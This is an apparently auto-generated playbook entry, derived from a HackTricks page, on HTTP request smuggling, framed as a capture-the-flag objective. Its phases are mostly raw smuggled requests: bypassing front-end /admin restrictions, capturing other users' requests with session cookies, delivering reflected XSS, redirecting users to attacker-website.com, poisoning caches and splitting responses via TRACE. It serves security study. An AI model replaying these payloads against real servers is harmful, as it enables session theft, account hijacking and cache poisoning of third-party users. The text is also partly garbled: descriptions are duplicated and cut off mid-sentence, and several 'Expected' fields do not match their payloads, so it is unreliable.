# HTTP Request Smuggling / HTTP Desync Attack

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EDAC8F59E488710E`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/http-request-smuggling/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/http-request-smuggling/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Both servers process the request based solely on the Content-Length header. This scenario typically does not lead to smuggling, as there's alignment in how both servers interpret the request length. Example: POST / HTTP/1.1 Host: vulnerable-website.com Content-Length: 16 Connection: keep-alive Normal Request

## Concept

Both servers process the request based solely on the Content-Length header. This scenario typically does not lead to smuggling, as there's alignment in how both servers interpret the request length. Example: POST / HTTP/1.1 Host: vulnerable-website.com Content-Length: 16 Connection: keep-alive Normal Request

## Objective

Reproduce the documented solution for HTTP Request Smuggling / HTTP Desync Attack and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Method:
- Send a request that, if the application is vulnerable, will cause the back-end server to wait for additional data.
- Example:
- POST / HTTP/1.1
- Host: vulnerable-website.com
- Transfer-Encoding: chunked
- Connection: keep-alive
- Content-Length: 4

## Tools

burpsuite, python, file

## Phases

### analysis: Forcing via hop-by-hop headers

Abusing hop-by-hop headers you could indicate the proxy to delete the header Content-Length or Transfer-Encoding so a HTTP request smuggling is possible to abuse. For more information about hop-by-hop headers visit: {% content-ref url="../abusing-hop-by-hop-headers.md" %} abusing-hop-by-hop-headers.md {% endcontent-ref %}

**Expected:** Connection: Content-Length

### analysis: Circumventing Front-End Security via HTTP Request Smuggling

Sometimes, front-end proxies enforce security measures, scrutinizing incoming requests. However, these measures can be circumvented by exploiting HTTP Request Smuggling, allowing unauthorized access to restricted endpoints. For instance, accessing /admin might be prohibited externally, with the front-end proxy actively blocking such attempts. Nonetheless, this proxy may neglect to inspect embedded requests within a smuggled HTTP request, leaving a loophole for bypassing these restrictions. Consi

Documented artifact:
POST / HTTP/1.1
Host: [redacted].web-security-academy.net
Cookie: session=[redacted]
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 67
Transfer-Encoding: chunked

0
GET /admin HTTP/1.1
Host: localhost
Content-Length: 10

x=

### analysis: Circumventing Front-End Security via HTTP Request Smuggling (command 2)

Sometimes, front-end proxies enforce security measures, scrutinizing incoming requests. However, these measures can be circumvented by exploiting HTTP Request Smuggling, allowing unauthorized access to restricted endpoints. For instance, accessing /admin might be prohibited externally, with the front-end proxy actively blocking such attempts. Nonetheless, this proxy may neglect to inspect embedded requests within a smuggled HTTP request, leaving a loophole for bypassing these restrictions. Consi

Documented artifact:
POST / HTTP/1.1
Host: [redacted].web-security-academy.net
Cookie: session=[redacted]
Content-Type: application/x-www-form-urlencoded
Connection: keep-alive
Content-Length: 4
Transfer-Encoding: chunked
2b
GET /admin HTTP/1.1
Host: localhost
a=x
0

### analysis: Revealing front-end request rewriting

Applications often employ a front-end server to modify incoming requests before passing them to the back-end server. A typical modification involves adding headers, such as X-Forwarded-For: , to relay the client's IP to the back-end. Understanding these modifications can be crucial, as it might reveal ways to bypass protections or uncover concealed information or endpoints. To investigate how a proxy alters a request, locate a POST parameter that the back-end echoes in the response. Then, craft

Documented artifact:
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 130
Connection: keep-alive
Transfer-Encoding: chunked

0

POST /search HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 100

search=

**Expected:** reveal ways to bypass protections or uncover concealed information or endpoints.

### analysis: Capturing other users' requests

It's feasible to capture the requests of the next user by appending a specific request as the value of a parameter during a POST operation. Here's how this can be accomplished: By appending the following request as the value of a parameter, you can store the subsequent client's request: In this scenario, the comment parameter is intended to store the contents within a post's comment section on a publicly accessible page. Consequently, the subsequent request's contents will appear as a comment. H

Documented artifact:
POST / HTTP/1.1
Host: ac031feb1eca352f8012bbe900fa00a1.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 319
Connection: keep-alive
Cookie: session=4X6SWQeR8KiOPZPF2Gpca2IKeA1v4KYi
Transfer-Encoding: chunked

0

POST /post/comment HTTP/1.1
Host: ac031feb1eca352f8012bbe900fa00a1.web-security-academy.net
Content-Length: 659
Content-Type: application/x-www-form-urlencoded
Cookie: session=4X6SWQeR8KiOPZPF2Gpca2IKeA1v4KYi

csrf=gpGAVAbj7pKq7VfFh45CAICeFCnancCM&postId=4&name=asdfghjklo&email=email%40email.com&comment=

### exploitation: Using HTTP request smuggling to exploit reflected XSS

HTTP Request Smuggling can be leveraged to exploit web pages vulnerable to Reflected XSS, offering significant advantages: Interaction with the target users is not required. Allows the exploitation of XSS in parts of the request that are normally unattainable, like HTTP request headers. In scenarios where a website is susceptible to Reflected XSS through the User-Agent header, the following payload demonstrates how to exploit this vulnerability: This payload is structured to exploit the vulnerab

Documented artifact:
POST / HTTP/1.1
Host: ac311fa41f0aa1e880b0594d008d009e.web-security-academy.net
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:75.0) Gecko/20100101 Firefox/75.0
Cookie: session=ac311fa41f0aa1e880b0594d008d009e
Transfer-Encoding: chunked
Connection: keep-alive
Content-Length: 213
Content-Type: application/x-www-form-urlencoded

0

GET /post?postId=2 HTTP/1.1
Host: ac311fa41f0aa1e880b0594d008d009e.web-security-academy.net
User-Agent: ">alert(1)
Content-Length: 10
Content-Type: application/x-www-form-urlencoded

A=

### exploitation: Exploiting On-site Redirects with HTTP Request Smuggling

Applications often redirect from one URL to another by using the hostname from the Host header in the redirect URL. This is common with web servers like Apache and IIS. For instance, requesting a folder without a trailing slash results in a redirect to include the slash: Results in: Though seemingly harmless, this behavior can be manipulated using HTTP request smuggling to redirect users to an external site. For example: This smuggled request could cause the next processed user request to be red

Documented artifact:
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 54
Connection: keep-alive
Transfer-Encoding: chunked

0

GET /home HTTP/1.1
Host: attacker-website.com
Foo: X

**Expected:** GET /home HTTP/1.1
Host: normal-website.com
...
HTTP/1.1 301 Moved Permanently
Location: https://normal-website.com/home/
...
HTTP/1.1 301 Moved Permanently
Location: https://attacker-website.com/home/

### exploitation: Exploiting On-site Redirects with HTTP Request Smuggling  (command 2)

Applications often redirect from one URL to another by using the hostname from the Host header in the redirect URL. This is common with web servers like Apache and IIS. For instance, requesting a folder without a trailing slash results in a redirect to include the slash: Results in: Though seemingly harmless, this behavior can be manipulated using HTTP request smuggling to redirect users to an external site. For example: This smuggled request could cause the next processed user request to be red

Documented artifact:
GET /home HTTP/1.1
Host: attacker-website.com
Foo: XGET /scripts/include.js HTTP/1.1
Host: vulnerable-website.com

**Expected:** GET /home HTTP/1.1
Host: normal-website.com
...
HTTP/1.1 301 Moved Permanently
Location: https://normal-website.com/home/
...
HTTP/1.1 301 Moved Permanently
Location: https://attacker-website.com/home/

### exploitation: Exploiting Web Cache Poisoning via HTTP Request Smuggling

Web cache poisoning can be executed if any component of the front-end infrastructure caches content, typically to enhance performance. By manipulating the server's response, it's possible to poison the cache. Previously, we observed how server responses could be altered to return a 404 error (refer to Basic Examples). Similarly, it’s feasible to trick the server into delivering /index.html content in response to a request for /static/include.js. Consequently, the /static/include.js content gets

Documented artifact:
POST / HTTP/1.1
Host: vulnerable.net
Content-Type: application/x-www-form-urlencoded
Connection: keep-alive
Content-Length: 124
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: attacker.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1

**Expected:** return a 404 error (refer to Basic Examples).

### analysis: Using HTTP request smuggling to perform web cache deception

What is the difference between web cache poisoning and web cache deception? In web cache poisoning, the attacker causes the application to store some malicious content in the cache, and this content is served from the cache to other application users. In web cache deception, the attacker causes the application to store some sensitive content belonging to another user in the cache, and the attacker then retrieves this content from the cache. The attacker crafts a smuggled request that fetches sen

Documented artifact:
`POST / HTTP/1.1`\
`Host: vulnerable-website.com`\
`Connection: keep-alive`\
`Content-Length: 43`\
`Transfer-Encoding: chunked`\
``\ `0`\``\
`GET /private/messages HTTP/1.1`\
`Foo: X`

### exploitation: Abusing TRACE via HTTP Request Smuggling

In this post is suggested that if the server has the method TRACE enabled it could be possible to abuse it with a HTTP Request Smuggling. This is because this method will reflect any header sent to the server as part of the body of the response. For example: Will send a response such as: An example on how to abuse this behaviour would be to smuggle first a HEAD request. This request will be responded with only the headers of a GET request (Content-Type among them). And smuggle immediately after

Documented artifact:
TRACE / HTTP/1.1
Host: example.com
XSS: alert("TRACE")

**Expected:** HTTP/1.1 200 OK
Content-Type: message/http
Content-Length: 115

TRACE / HTTP/1.1
Host: vulnerable.com
XSS: alert("TRACE")
X-Forwarded-For: xxx.xxx.xxx.xxx

### exploitation: Abusing TRACE via HTTP Response Splitting

Continue following this post is suggested another way to abuse the TRACE method. As commented, smuggling a HEAD request and a TRACE request it's possible to control some reflected data in the response to the HEAD request. The length of the body of the HEAD request is basically indicated in the Content-Length header and is formed by the response to the TRACE request. Therefore, the new idea would be that, knowing this Content-Length and the data given in the TRACE response, it's possible to make

Documented artifact:
GET / HTTP/1.1
Host: example.com
Content-Length: 360

HEAD /smuggled HTTP/1.1
Host: example.com

POST /reflect HTTP/1.1
Host: example.com

SOME_PADDINGXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXHTTP/1.1 200 Ok\r\n
Content-Type: text/html\r\n
Cache-Control: max-age=1000000\r\n
Content-Length: 44\r\n
\r\n
alert("response splitting")

**Expected:** HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 0

HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 165

HTTP/1.1 200 OK
Content-Type: text/plain
Content-Length: 243

SOME_PADDINGXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXHTTP/1.1 200 Ok
Content-Type: text/html
Cache-Control: max-age=1000000
Content-Length: 50

alert(“arbitrary response”)

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/http-request-smuggling/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/http-request-smuggling/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
